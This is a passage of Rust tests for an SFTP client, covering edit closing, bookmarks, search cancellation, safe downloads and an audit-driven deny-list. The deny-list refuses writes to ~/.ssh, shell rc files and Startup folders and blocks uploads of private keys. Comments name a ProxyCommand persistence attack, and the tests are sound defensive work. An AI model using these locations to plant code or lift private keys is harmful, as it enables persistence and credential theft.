        let (registry, sync, _fx, staged) =
            registered_edit(&local, std::time::Duration::from_millis(80)).await;
        std::fs::write(&staged, b"saved, but no event arrived").unwrap();
        let answer = stop_editing(&registry).await;
        assert_kept(&answer, NOT_ON_THE_SERVER);
        assert!(still_open(&registry, &sync, &staged));
    }

    /// A copy the server has - untouched, or saved and uploaded - closes
    /// without a question, as before.
    #[cfg(unix)]
    #[tokio::test]
    async fn rw_fix4_stop_editing_closes_a_copy_the_server_has_without_asking() {
        for saved in [false, true] {
            let local = LocalDir::new();
            let (registry, sync, fx, staged) =
                registered_edit(&local, std::time::Duration::from_millis(80)).await;
            if saved {
                std::fs::write(&staged, b"my edit").unwrap();
                sync.clone().react(WatchVerdict::Save).await;
                assert_eq!(fx.read("/srv/app.conf"), b"my edit", "the save went in");
            }
            assert_eq!(
                stop_editing(&registry).await,
                serde_json::json!({ "ok": true }),
                "saved={saved}"
            );
            assert!(closed(&registry, &sync, &staged), "saved={saved}");
        }
        // No edit open for the file: nothing to close, nothing to ask.
        let registry = EditRegistry::new();
        assert_eq!(
            stop_editing(&registry).await,
            serde_json::json!({ "ok": true })
        );
    }

    /// `force` closes at once, changes or not - the choice the question
    /// offers.
    #[cfg(unix)]
    #[tokio::test]
    async fn rw_fix4_stop_editing_with_force_closes_at_once() {
        let local = LocalDir::new();
        let (registry, sync, _fx, staged) =
            registered_edit(&local, std::time::Duration::from_secs(600)).await;
        std::fs::write(&staged, b"my edit").unwrap();
        let pending = tokio::spawn(sync.clone().react(WatchVerdict::Save));
        let answer = close_edit_in(
            &registry,
            EDIT_KEY,
            true,
            std::time::Duration::from_secs(60),
        )
        .await
        .unwrap();
        assert_eq!(answer, serde_json::json!({ "ok": true }));
        assert!(closed(&registry, &sync, &staged));
        pending.abort();
    }

    /// An upload of the file that is running: "Stop editing" waits for it,
    /// then decides - and while it runs past the wait, the edit stays open.
    #[cfg(unix)]
    #[tokio::test]
    async fn rw_fix4_stop_editing_waits_for_an_upload_that_is_running() {
        use sha2::{Digest, Sha256};
        let local = LocalDir::new();
        let (registry, sync, _fx, staged) =
            registered_edit(&local, std::time::Duration::from_millis(80)).await;
        std::fs::write(&staged, b"my edit").unwrap();
        // The upload holds the edit's turn until the server has the save.
        let turn = sync.upload_lock.lock().await;
        let upload = async {
            tokio::time::sleep(std::time::Duration::from_millis(200)).await;
            *sync.synced.lock().unwrap() = Some(format!("{:x}", Sha256::digest(b"my edit")));
            drop(turn);
        };
        let (answer, ()) = tokio::join!(stop_editing(&registry), upload);
        assert_eq!(
            answer,
            serde_json::json!({ "ok": true }),
            "waited, then closed"
        );
        assert!(closed(&registry, &sync, &staged));

        // One that does not end within the wait.
        let local = LocalDir::new();
        let (registry, sync, _fx, staged) =
            registered_edit(&local, std::time::Duration::from_millis(80)).await;
        std::fs::write(&staged, b"my edit").unwrap();
        let _uploading = sync.upload_lock.lock().await;
        let answer = close_edit_in(
            &registry,
            EDIT_KEY,
            false,
            std::time::Duration::from_millis(300),
        )
        .await
        .unwrap();
        assert_kept(
            &answer,
            "link.conf is still being uploaded. Stop editing and lose any changes that do not \
             reach the server?",
        );
        assert!(still_open(&registry, &sync, &staged));
    }

    /// When it cannot tell - the local copy cannot be read, or what the
    /// server holds is not known - it asks; it never deletes silently.
    #[cfg(unix)]
    #[tokio::test]
    async fn rw_fix4_stop_editing_never_closes_a_copy_it_cannot_check() {
        let local = LocalDir::new();
        let (registry, sync, _fx, staged) =
            registered_edit(&local, std::time::Duration::from_millis(80)).await;
        // The copy is no longer a file anyone can read.
        std::fs::remove_file(&staged).unwrap();
        std::fs::create_dir(&staged).unwrap();
        let answer = stop_editing(&registry).await;
        assert_eq!(answer["ok"], false, "{answer}");
        assert_eq!(answer["unsynced"], true, "{answer}");
        let says = answer["error"].as_str().unwrap_or_default();
        assert!(
            says.starts_with("Could not tell whether the server has everything in link.conf (")
                && says.ends_with("). Stop editing and lose any changes that are not on it?"),
            "{answer}"
        );
        assert!(registry.live_for_key(EDIT_KEY).is_some() && !sync.is_stopped());

        // Nothing known to be on the server.
        let local = LocalDir::new();
        let (sftp, _fx) = crate::sftp::testkit::serve().await;
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, b"v1").unwrap();
        let (sync, _events) = edit_sync_with(sftp, &staged, "/srv/app.conf", None, None).await;
        let registry = EditRegistry::new();
        registry.insert(
            EDIT_KEY.into(),
            EditWatch {
                session_id: "sess".into(),
                watcher: None,
                sync: sync.clone(),
            },
        );
        let answer = stop_editing(&registry).await;
        assert_eq!(answer["unsynced"], true, "{answer}");
        assert!(still_open(&registry, &sync, &staged));
    }

    /// While "Stop editing" waited for the edit's turn (up to 10 s) and
    /// hashed its copy, a reopen of the file was handed that same edit - and
    /// the stop then ended it and deleted the copy the editor had just
    /// reopened, so its later saves were lost. A reopen is refused while the
    /// stop decides; once the stop keeps the edit (`unsynced`), it is handed
    /// out again.
    #[cfg(unix)]
    #[tokio::test]
    async fn fw_r5_an_edit_being_closed_is_not_handed_out_again() {
        let local = LocalDir::new();
        let (registry, sync, _fx, staged) =
            registered_edit(&local, std::time::Duration::from_millis(80)).await;
        let (reopen_sftp, _reopen_fx) = crate::sftp::testkit::serve().await;
        let reopen_sftp = Arc::new(reopen_sftp);
        let emit: Arc<dyn Fn(serde_json::Value) + Send + Sync> = Arc::new(|_| {});
        let reopen = || {
            open_for_edit_in(
                &registry,
                reopen_sftp.clone(),
                "sess".into(),
                "/link.conf".into(),
                local.0.clone(),
                emit.clone(),
            )
        };
        // An upload holds the edit's turn: the stop waits for it.
        let turn = sync.upload_lock.lock().await;
        let probe = async {
            let waited = std::time::Instant::now();
            while !sync.is_closing() {
                assert!(
                    waited.elapsed() < std::time::Duration::from_secs(30),
                    "the stop never started deciding"
                );
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            let refused = reopen().await;
            // A save the stop will find when it gets the turn.
            std::fs::write(&staged, b"saved while the stop waited").unwrap();
            drop(turn);
            refused
        };
        let (answer, refused) = tokio::join!(stop_editing(&registry), probe);
        assert_eq!(
            refused
                .expect_err("an edit being closed is not handed out")
                .0,
            "link.conf is being closed - try again when it has stopped."
        );
        assert_kept(&answer, NOT_ON_THE_SERVER);
        assert!(still_open(&registry, &sync, &staged));
        assert!(!sync.is_closing(), "the mark went with the answer");
        let again = reopen().await.expect("kept open: handed out again");
        assert_eq!(again["reused"], true, "{again}");
        assert_eq!(again["editId"], "edit-1", "{again}");
        assert_eq!(
            again["localPath"].as_str(),
            Some(staged.display().to_string().as_str())
        );
    }

    // ─── local pane commands off the main thread (A7-48) ─────────────────────

    #[test]
    fn the_drives_are_the_letters_that_the_system_says() {
        assert_eq!(drive_roots(0), Vec::<String>::new());
        assert_eq!(drive_roots(0b1100), ["C:\\", "D:\\"]);
        assert_eq!(drive_roots(1 | 1 << 25), ["A:\\", "Z:\\"]);
        // Windows always has the drive it is on.
        assert_eq!(local_drives().is_empty(), !cfg!(windows));
    }

    /// The commands became `async` (the blocking filesystem work runs in
    /// `spawn_blocking`); what they return must not have changed.
    #[tokio::test]
    async fn local_list_keeps_its_shape_when_run_async() {
        let dir = std::env::temp_dir().join(format!("sshspan-ll-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(dir.join("zdir")).unwrap();
        std::fs::write(dir.join("b.txt"), b"12345").unwrap();
        std::fs::write(dir.join("a.txt"), b"1").unwrap();

        let vault = super::super::VaultPasswordStore::new();
        vault.set("pw".into());
        let v = local_list_in(&vault, dir.display().to_string())
            .await
            .unwrap();

        let names: Vec<&str> = v["entries"]
            .as_array()
            .unwrap()
            .iter()
            .map(|e| e["name"].as_str().unwrap())
            .collect();
        assert_eq!(
            names,
            vec!["zdir", "a.txt", "b.txt"],
            "dirs first, then by name"
        );
        assert_eq!(v["entries"][2]["size"], 5);
        assert_eq!(v["entries"][0]["isDir"], true);
        assert_eq!(v["path"], dir.display().to_string());
        assert_eq!(v["drives"], serde_json::json!(local_drives()));
        assert!(
            local_list_in(&vault, dir.join("missing").display().to_string())
                .await
                .is_err()
        );
        // A locked vault lists nothing: not even a folder that exists.
        vault.clear();
        let locked = local_list_in(&vault, dir.display().to_string()).await;
        assert_eq!(locked.unwrap_err().0, "Vault is locked.");
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn local_remove_deletes_trees_and_files() {
        let dir = std::env::temp_dir().join(format!("sshspan-lr-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(dir.join("a/b")).unwrap();
        std::fs::write(dir.join("a/b/f.txt"), b"x").unwrap();

        local_remove_blocking(&dir.join("a").display().to_string(), true).expect("remove tree");
        assert!(!dir.join("a").exists());
        // Nothing there any more.
        assert!(local_remove_blocking(&dir.join("a").display().to_string(), true).is_err());
        // A single file.
        std::fs::write(dir.join("f.txt"), b"x").unwrap();
        local_remove_blocking(&dir.join("f.txt").display().to_string(), false).unwrap();
        assert!(!dir.join("f.txt").exists());
        std::fs::remove_dir_all(&dir).ok();
    }

    /// What a delete must refuse, checked through the validator the delete
    /// runs first - NOT by pointing the destructive command at real paths: a
    /// regression there would delete real files from whoever runs the suite.
    #[test]
    fn local_remove_validation_refuses_the_dangerous_targets() {
        let app_data = ProjectDirs::from("org", "sshspan", "SSHSpan")
            .unwrap()
            .data_dir()
            .join("sshspan.db");
        let mut targets = vec![
            app_data.display().to_string(),
            "/etc/hosts".to_string(),
            "relative".to_string(),
            "/".to_string(),
        ];
        if let Some(home) = dirs::home_dir() {
            targets.push(home.join(".ssh").display().to_string());
            targets.push(home.join(".bashrc").display().to_string());
        }
        for p in targets {
            assert!(
                validate_local_target(&p, LocalAccess::Write).is_err(),
                "must refuse to delete {p}"
            );
        }
    }

    // ─── bookmarks ───────────────────────────────────────────────────────────

    /// A bookmark that is added and one that is edited go through the same
    /// checks, and one that an older version saved is left alone.
    #[test]
    fn a_bookmark_that_is_new_or_changed_is_checked() {
        let b = |name: &str, remote: &str, local: Option<&str>| Bookmark {
            name: name.into(),
            remote_path: remote.into(),
            local_path: local.map(String::from),
        };
        let www = b("www", "/var/www", None);
        for local in [
            None,
            Some(""),
            Some("/home/me"),
            Some(r"C:\Users\me"),
            Some("D:/x"),
            Some(r"\\nas\share"),
        ] {
            let new = [www.clone(), b("two", "/", local)];
            assert_eq!(check_bookmarks(&new, &[]), Ok(()), "{local:?}");
        }
        for (new, why) in [
            (b(" ", "/a", None), "A bookmark needs a name."),
            (
                b("www", "/a", None),
                "A bookmark named \"www\" is there already.",
            ),
            (www.clone(), "A bookmark named \"www\" is there already."),
            (
                b("a", "a", None),
                "The remote folder of a bookmark must start with /.",
            ),
            (
                b("a", "", None),
                "The remote folder of a bookmark must start with /.",
            ),
            (
                b("a", "/a", Some("me/x")),
                "The local folder of a bookmark must be a full path.",
            ),
            (
                b("a", "/a", Some("C:x")),
                "The local folder of a bookmark must be a full path.",
            ),
        ] {
            let saved = [www.clone()];
            assert_eq!(
                check_bookmarks(&[www.clone(), new.clone()], &saved),
                Err(why.into())
            );
            assert_eq!(
                check_bookmarks(&[new, www.clone()], &[b("old", "/old", None), www.clone()])
                    .map_err(|e| e.contains("bookmark")),
                Err(true)
            );
        }

        // Two of one name from before: they can be moved, removed and changed,
        // but no third one comes.
        let odd = b("", "home", Some("x"));
        let old = [www.clone(), b("www", "/srv", None), odd.clone()];
        let moved = [odd, old[1].clone(), www.clone()];
        assert_eq!(check_bookmarks(&moved, &old), Ok(()));
        assert_eq!(check_bookmarks(&old[1..], &old), Ok(()));
        for other in [b("srv", "/srv", None), b("www", "/new", None)] {
            assert_eq!(check_bookmarks(&[www.clone(), other], &old), Ok(()));
        }
        let third = [&old[..], &[b("www", "/x", None)]].concat();
        assert!(check_bookmarks(&third, &old).is_err());
    }

    // ─── search ids and cancellation (A7-21) ─────────────────────────────────

    /// A search run over `sftp` whose events land in the returned list.
    /// `on_match` runs inside the emit callback for every non-final event.
    #[cfg(unix)]
    fn search_run(
        sftp: crate::sftp::session::SftpSession,
        search_id: Option<&str>,
        needle: &str,
        cancel: Arc<std::sync::atomic::AtomicBool>,
        on_match: impl Fn() + Send + Sync + 'static,
    ) -> (
        Arc<SearchRun>,
        Arc<std::sync::Mutex<Vec<serde_json::Value>>>,
    ) {
        let events = Arc::new(std::sync::Mutex::new(Vec::new()));
        let sink = events.clone();
        let emit: SearchEmit = Arc::new(move |payload: serde_json::Value| {
            if payload["done"] == serde_json::json!(false) {
                on_match();
            }
            sink.lock().unwrap().push(payload);
        });
        let run = Arc::new(SearchRun {
            sftp: Arc::new(sftp),
            emit,
            session_id: "sess".into(),
            search_id: search_id.map(String::from),
            needle: needle.to_lowercase(),
            max_depth: 10,
            cancel,
            matched: std::sync::atomic::AtomicUsize::new(0),
            scanned: std::sync::atomic::AtomicUsize::new(0),
            capped: std::sync::atomic::AtomicBool::new(false),
            started: std::time::Instant::now(),
        });
        (run, events)
    }

    #[cfg(unix)]
    fn no_cancel() -> Arc<std::sync::atomic::AtomicBool> {
        Arc::new(std::sync::atomic::AtomicBool::new(false))
    }

    /// Every event of a search - matches and the final summary - names the
    /// search it belongs to, so a renderer that started a second search can
    /// drop the first one's stragglers instead of mixing them in or letting
    /// the stale `done` end the live listener.
    #[cfg(unix)]
    #[tokio::test]
    async fn every_search_event_carries_the_search_id() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/a/Needle-1.txt", b"1");
        fx.write("/a/b/needle-2.txt", b"2");
        fx.mkdir("/c/needle-dir");
        fx.write("/c/other.txt", b"3");
        let (run, events) = search_run(sftp, Some("s-1"), "NEEDLE", no_cancel(), || {});

        run_search(run, "/".to_string()).await;

        let events = events.lock().unwrap();
        assert_eq!(events.len(), 4, "3 matches + the summary: {events:?}");
        assert!(
            events
                .iter()
                .all(|e| e["searchId"] == "s-1" && e["sessionId"] == "sess"),
            "{events:?}"
        );
        let mut hits: Vec<(&str, bool)> = events
            .iter()
            .filter(|e| e["done"] == false)
            .map(|e| (e["path"].as_str().unwrap(), e["isDir"].as_bool().unwrap()))
            .collect();
        hits.sort();
        assert_eq!(
            hits,
            vec![
                ("/a/Needle-1.txt", false),
                ("/a/b/needle-2.txt", false),
                ("/c/needle-dir", true),
            ]
        );
        let done = events.last().unwrap();
        assert_eq!(done["done"], true);
        assert_eq!(
            (
                done["matched"].as_u64(),
                done["cancelled"].as_bool(),
                done["capped"].as_bool()
            ),
            (Some(3), Some(false), Some(false))
        );
    }

    /// A caller that sends no id (an older renderer) gets `null`, not a
    /// missing key and not a made-up id.
    #[cfg(unix)]
    #[tokio::test]
    async fn search_without_an_id_reports_null() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/hit.txt", b"x");
        let (run, events) = search_run(sftp, None, "hit", no_cancel(), || {});

        run_search(run, "/".to_string()).await;

        let events = events.lock().unwrap();
        assert!(events
            .iter()
            .all(|e| e["searchId"].is_null() && e.get("searchId").is_some()));
        assert_eq!(events.len(), 2);
    }

    /// The point of the cancel flag: a walk that is told to stop stops - here
    /// after the first of thirty matches - and its summary says `cancelled`.
    #[cfg(unix)]
    #[tokio::test]
    async fn cancelling_mid_search_stops_the_walk_and_says_so() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        for i in 0..30 {
            fx.write(&format!("/hit-{i}.txt"), b"x");
        }
        let cancel = no_cancel();
        let flag = cancel.clone();
        let (run, events) = search_run(sftp, Some("s-2"), "hit", cancel, move || {
            flag.store(true, std::sync::atomic::Ordering::SeqCst)
        });

        run_search(run, "/".to_string()).await;

        let events = events.lock().unwrap();
        let matches = events.iter().filter(|e| e["done"] == false).count();
        assert_eq!(matches, 1, "walk must stop right after the cancel");
        let done = events.last().unwrap();
        assert_eq!(
            (done["done"].as_bool(), done["cancelled"].as_bool()),
            (Some(true), Some(true))
        );
        assert_eq!(done["searchId"], "s-2");
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn a_search_cancelled_before_it_starts_finds_nothing() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/hit.txt", b"x");
        let cancel = Arc::new(std::sync::atomic::AtomicBool::new(true));
        let (run, events) = search_run(sftp, Some("s-3"), "hit", cancel, || {});

        run_search(run, "/".to_string()).await;

        let events = events.lock().unwrap();
        assert_eq!(events.len(), 1);
        assert_eq!(events[0]["cancelled"], true);
    }

    // ─── the download of an edited file must not destroy what it replaces (A7-34) ───

    /// A scratch local directory, removed on drop.
    #[cfg(unix)]
    struct LocalDir(PathBuf);
    #[cfg(unix)]
    impl LocalDir {
        fn new() -> Self {
            let p = std::env::temp_dir().join(format!("sshspan-dl-{}", uuid::Uuid::new_v4()));
            std::fs::create_dir_all(&p).unwrap();
            Self(p)
        }
        fn file(&self, name: &str) -> String {
            self.0.join(name).display().to_string()
        }
    }
    #[cfg(unix)]
    impl Drop for LocalDir {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    /// [`super::download_to_hashed`], without what it says of the file.
    #[cfg(unix)]
    async fn download_to(
        sftp: &crate::sftp::session::SftpSession,
        remote: &str,
        local: &str,
    ) -> Result<(), CmdError> {
        let done = super::download_to_hashed(sftp, remote, local).await;
        done.map(drop)
    }

    /// The scenario of the finding: the user picks an EXISTING file in the save
    /// dialog and confirms "replace", the connection drops half way. The
    /// original used to be unlinked up front and replaced by a truncated file
    /// of the same name.
    #[cfg(unix)]
    #[tokio::test]
    async fn failed_download_leaves_the_file_it_was_replacing_untouched() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/big.bin", &vec![7u8; 3 * 1024 * 1024]);
        fx.knobs.lock().unwrap().read_fail_at = Some(1024 * 1024);
        let local = LocalDir::new();
        let dest = local.file("big.bin");
        std::fs::write(&dest, b"ORIGINAL").unwrap();

        let err = download_to(&sftp, "/big.bin", &dest).await.unwrap_err();

        assert!(err.to_string().contains("download failed"), "{err}");
        assert!(
            std::fs::read(&dest).unwrap() == b"ORIGINAL",
            "the file being replaced was damaged"
        );
        assert!(
            !std::path::Path::new(&tfq::part_path(&dest)).exists(),
            "the partial must be cleaned up"
        );
    }

    /// A server that ends the file early (rotated/truncated log): the existing
    /// `download incomplete` error stays, and the original still survives.
    #[cfg(unix)]
    #[tokio::test]
    async fn short_download_leaves_the_original_and_no_partial() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/log.txt", &vec![1u8; 500_000]);
        fx.knobs.lock().unwrap().read_eof_at = Some(100);
        let local = LocalDir::new();
        let dest = local.file("log.txt");
        std::fs::write(&dest, b"ORIGINAL").unwrap();

        let err = download_to(&sftp, "/log.txt", &dest).await.unwrap_err();

        assert!(err.to_string().contains("download incomplete"), "{err}");
        assert!(
            std::fs::read(&dest).unwrap() == b"ORIGINAL",
            "the file being replaced was damaged"
        );
        assert!(!std::path::Path::new(&tfq::part_path(&dest)).exists());
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn successful_download_replaces_the_file_and_leaves_no_partial() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        let payload: Vec<u8> = (0..=255u8).cycle().take(700_000).collect();
        fx.write("/ok.bin", &payload);
        let local = LocalDir::new();
        let dest = local.file("ok.bin");
        std::fs::write(&dest, b"ORIGINAL").unwrap();

        download_to(&sftp, "/ok.bin", &dest)
            .await
            .expect("download");

        assert!(std::fs::read(&dest).unwrap() == payload, "wrong content");
        assert!(!std::path::Path::new(&tfq::part_path(&dest)).exists());
    }

    /// A download over a file keeps that file's permissions, and the
    /// user's own `<name>.part` beside it, as the queue does.
    #[cfg(unix)]
    #[tokio::test]
    async fn a_download_to_edit_keeps_the_old_permissions_and_a_users_part_file() {
        use std::os::unix::fs::PermissionsExt;
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/run.sh", b"new");
        let local = LocalDir::new();
        let dest = local.file("run.sh");
        std::fs::write(&dest, b"old").unwrap();
        std::fs::set_permissions(&dest, PermissionsExt::from_mode(0o755)).unwrap();
        let own = local.file("run.sh.part");
        std::fs::write(&own, b"the user's").unwrap();

        download_to(&sftp, "/run.sh", &dest)
            .await
            .expect("download");

        assert_eq!(std::fs::read(&dest).unwrap(), b"new");
        let mode = std::fs::metadata(&dest).unwrap().permissions().mode();
        assert_eq!(mode & 0o7777, 0o755);
        assert_eq!(std::fs::read(&own).unwrap(), b"the user's");
    }

    /// The save dialog asks about the file that is there, not about one that
    /// turns up during the download, and it does not say that a file is a link:
    /// both stay as they are.
    #[cfg(unix)]
    #[tokio::test]
    async fn a_download_to_edit_replaces_no_link_and_nothing_that_turns_up() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/big.bin", &vec![7u8; 3 * 1024 * 1024]);
        let local = LocalDir::new();
        let dest = local.file("big.bin");
        let part = tfq::part_path(&dest);
        let (result, ()) = tokio::join!(download_to(&sftp, "/big.bin", &dest), async {
            while !std::path::Path::new(&part).exists() {
                tokio::task::yield_now().await;
            }
            std::fs::write(&dest, b"theirs").unwrap();
        });
        let why = result.unwrap_err().to_string();
        assert!(why.contains("already exists"), "{why}");
        assert_eq!(std::fs::read(&dest).unwrap(), b"theirs");
        assert!(!std::path::Path::new(&part).exists());

        let link = local.file("link");
        std::os::unix::fs::symlink("big.bin", &link).unwrap();
        let why = download_to(&sftp, "/big.bin", &link)
            .await
            .unwrap_err()
            .to_string();
        assert!(why.contains("is a link to "), "{why}");
        assert!(std::path::Path::new(&link).is_symlink());
        assert_eq!(std::fs::read(&dest).unwrap(), b"theirs");
    }

    // ─── sensitive local locations (A6-02) ───────────────────────────────────

    /// The shape of the reproduction in the audit: a compromised renderer
    /// downloads attacker-controlled text over `~/.ssh/config` (a `ProxyCommand`
    /// there runs on the next `ssh`) or over SSHSpan's own managed ssh config.
    #[test]
    fn writes_into_ssh_dir_and_managed_config_dir_are_refused() {
        let Some(home) = dirs::home_dir() else { return };
        for target in [
            home.join(".ssh").join("config"),
            home.join(".ssh").join("authorized_keys"),
            home.join(".ssh").join("new-subdir").join("x"),
            home.join(".ssh"), // a `dest_dir` aimed at the directory itself
        ] {
            assert!(
                validate_sftp_local_path(&target.display().to_string(), LocalAccess::Write)
                    .is_err(),
                "write must be refused: {}",
                target.display()
            );
        }
        let managed = ProjectDirs::from("org", "sshspan", "SSHSpan")
            .expect("project dirs")
            .config_dir()
            .join("ssh")
            .join("config");
        for access in [LocalAccess::Write, LocalAccess::Read] {
            assert!(
                validate_sftp_local_path(&managed.display().to_string(), access).is_err(),
                "managed config must be refused for {access:?}"
            );
        }
        // An ordinary location stays usable.
        assert!(validate_sftp_local_path(
            &home
                .join("projects")
                .join("notes.txt")
                .display()
                .to_string(),
            LocalAccess::Write
        )
        .is_ok());
    }

    /// Uploading is not the same hazard as writing: private keys must not be
    /// liftable out to a server, but public keys are shareable by definition
    /// and putting one on a server is an everyday SSH task. The rule is by
    /// DIRECTORY (a private key can be called anything), so `config`,
    /// `known_hosts` and `authorized_keys` are refused too - accepted: copy
    /// them out of `~/.ssh` to upload them.
    #[test]
    fn reading_ssh_dir_allows_public_keys_only() {
        let Some(home) = dirs::home_dir() else { return };
        let ssh = home.join(".ssh");
        let path = |name: &str| ssh.join(name).display().to_string();
        assert!(validate_sftp_local_path(&path("id_ed25519.pub"), LocalAccess::Read).is_ok());
        assert!(validate_sftp_local_path(&path("id_ed25519.PUB"), LocalAccess::Read).is_ok());
        assert!(validate_sftp_local_path(&path("id_ed25519"), LocalAccess::Read).is_err());
        assert!(validate_sftp_local_path(&path("work.pem"), LocalAccess::Read).is_err());
        for name in ["config", "known_hosts", "authorized_keys"] {
            assert!(
                validate_sftp_local_path(&path(name), LocalAccess::Read).is_err(),
                "{name} is under ~/.ssh and is not a public key"
            );
        }
        // ...but nothing is WRITTEN there, public key or not.
        assert!(validate_sftp_local_path(&path("id_ed25519.pub"), LocalAccess::Write).is_err());
    }

    /// Shell startup files are a write-only denial: planting one is code
    /// execution at the next login, but uploading a dotfile to a server is
    /// ordinary dotfile syncing.
    #[test]
    fn shell_rc_files_are_refused_for_writes_not_reads() {
        let Some(home) = dirs::home_dir() else { return };
        for name in [".bashrc", ".bash_profile", ".profile", ".zshrc", ".zshenv"] {
            let p = home.join(name).display().to_string();
            assert!(
                validate_sftp_local_path(&p, LocalAccess::Write).is_err(),
                "{name} must not be writable"
            );
            assert!(
                validate_sftp_local_path(&p, LocalAccess::Read).is_ok(),
                "{name} may be uploaded"
            );
        }
        // (`.vimrc` was the example here; it is an editor startup file that
        // is refused too.)
        let other = home.join("notes.txt").display().to_string();
        assert!(validate_sftp_local_path(&other, LocalAccess::Write).is_ok());
    }

    /// This machine's folder settings are on the write deny-list: the save
    /// dialogs open in the Downloads folder they name.
    #[test]
    fn fw_s2_this_machines_folder_settings_are_refused_for_writes() {
        let Some(home) = dirs::home_dir() else { return };
        for name in ["user-dirs.dirs", "user-dirs.locale"] {
            let p = join_parts(&home, ".config")
                .join(name)
                .display()
                .to_string();
            assert_eq!(
                validate_sftp_local_path(&p, LocalAccess::Write).map_err(|e| e.0),
                Err(FOLDER_SETTINGS_REFUSAL.to_string()),
                "{p}"
            );
            assert!(
                validate_sftp_local_path(&p, LocalAccess::Read).is_ok(),
                "{p} may be uploaded"
            );
        }
    }

    /// Pure layout check of the Windows Startup folders (the code path itself
    /// only runs on Windows).
    #[test]
    fn windows_startup_folders_sit_under_both_start_menu_roots() {
        use std::path::Path;
        let dirs = windows_startup_dirs(Some(Path::new("/r/AppData")), Some(Path::new("/r/PD")));
        assert_eq!(
            dirs,
            vec![
                Path::new("/r/AppData/Microsoft/Windows/Start Menu/Programs/Startup"),
                Path::new("/r/PD/Microsoft/Windows/Start Menu/Programs/Startup"),
            ]
        );
        assert!(windows_startup_dirs(None, None).is_empty());
    }

    /// The fixture's locations under `base`, before they are resolved (for
    /// a test that changes one). The system folders are the real ones.
    fn fixture_locations(base: &std::path::Path) -> Locations {
        Locations {
            managed_config_dir: Some(base.join("cfg")),
            ssh_dir: Some(base.join("home/.ssh")),
            startup_dirs: windows_startup_dirs(Some(&base.join("AppData")), None),
            shell_startup: vec![base.join("home/.bashrc")],
            program_files: vec![base.join("home/.gitconfig")],
            folder_settings: folder_settings_locations(&[join_parts(base, "home/.config")]),
            handler_settings: Vec::new(),
            config_dirs: Vec::new(),
            app_program: vec![
                base.join("opt/SSHSpan"),
                base.join("home/Apps/SSHSpan.AppImage"),
                base.join("home/Downloads/sshspan.exe"),
            ],
            app_program_dll_dirs: vec![base.join("home/Downloads")],
            app_data: vec![base.join("local").join(BUNDLE_IDENTIFIER)],
            app_data_dir: Some(base.join("data")),
            system_dirs: crate::commands::system_dirs(),
        }
    }

    fn sensitive_fixture(base: &std::path::Path) -> SensitiveLocations {
        fixture_locations(base).resolve()
    }

    #[test]
    fn refusal_rules_per_access_mode() {
        let base = std::path::PathBuf::from("/fixture");
        let s = sensitive_fixture(&base);
        let startup = base.join("AppData/Microsoft/Windows/Start Menu/Programs/Startup/x.lnk");
        let rc = base.join("home/.bashrc");
        let key = base.join("home/.ssh/id_rsa");
        let pubkey = base.join("home/.ssh/id_rsa.pub");
        let managed = base.join("cfg/ssh/config");
        let elsewhere = base.join("home/docs/a.txt");

        assert!(s.refusal(&startup, LocalAccess::Write).is_some());
        assert!(s.refusal(&startup, LocalAccess::Read).is_none());
        assert!(s.refusal(&rc, LocalAccess::Write).is_some());
        assert!(s.refusal(&rc, LocalAccess::Read).is_none());
        assert!(s.refusal(&key, LocalAccess::Write).is_some());
        assert!(s.refusal(&key, LocalAccess::Read).is_some());
        assert!(s.refusal(&pubkey, LocalAccess::Read).is_none());
        assert!(s.refusal(&pubkey, LocalAccess::Write).is_some());
        assert!(s.refusal(&managed, LocalAccess::Write).is_some());
        assert!(s.refusal(&managed, LocalAccess::Read).is_some());
        // `Basic` (a dialog-approved path, or just revealing a folder) skips
        // the sensitive list entirely; unrelated paths are never refused.
        for p in [&startup, &rc, &key, &managed] {
            assert!(s.refusal(p, LocalAccess::Basic).is_none());
        }
        for access in [LocalAccess::Write, LocalAccess::Read, LocalAccess::Basic] {
            assert!(s.refusal(&elsewhere, access).is_none());
        }
        // Component-wise: a sibling that merely shares a prefix is not inside.
        assert!(s
            .refusal(&base.join("home/.ssh-backup/id_rsa"), LocalAccess::Write)
            .is_none());
    }

    /// `~/.ssh` is very often a symlink into a dotfiles checkout; the path the
    /// guard sees after resolving it must still be recognised.
    #[cfg(unix)]
    #[test]
    fn a_symlinked_ssh_dir_is_still_recognised() {
        let base = std::env::temp_dir().join(format!("sshspan-sens-{}", uuid::Uuid::new_v4()));
        let real = base.join("dotfiles/ssh");
        std::fs::create_dir_all(&real).unwrap();
        std::fs::create_dir_all(base.join("home")).unwrap();
        std::os::unix::fs::symlink(&real, base.join("home/.ssh")).unwrap();
        std::fs::write(real.join("config"), b"Host x").unwrap();
        let s = Locations {
            ssh_dir: Some(base.join("home/.ssh")),
            ..Locations::default()
        }
        .resolve();

        // Through the link, and as the resolved target (what canonicalising an
        // existing path yields).
        for p in [base.join("home/.ssh/config"), real.join("config")] {
            assert!(
                validate_sftp_local_path_with(&p.display().to_string(), LocalAccess::Write, &s)
                    .is_err(),
                "{} must be refused",
                p.display()
            );
        }
        // A NOT-yet-existing file under the link resolves through its parent.
        assert!(validate_sftp_local_path_with(
            &base.join("home/.ssh/new_file").display().to_string(),
            LocalAccess::Write,
            &s
        )
        .is_err());
        std::fs::remove_dir_all(&base).ok();
    }

    /// A dialog-approved path (`Basic`) may sit in a sensitive place - the user
    /// chose it - but never in app data or a system directory.
    #[cfg(unix)]
    #[test]
    fn dialog_approved_paths_skip_only_the_sensitive_list() {
        let base = std::path::PathBuf::from("/fixture");
        let s = sensitive_fixture(&base);
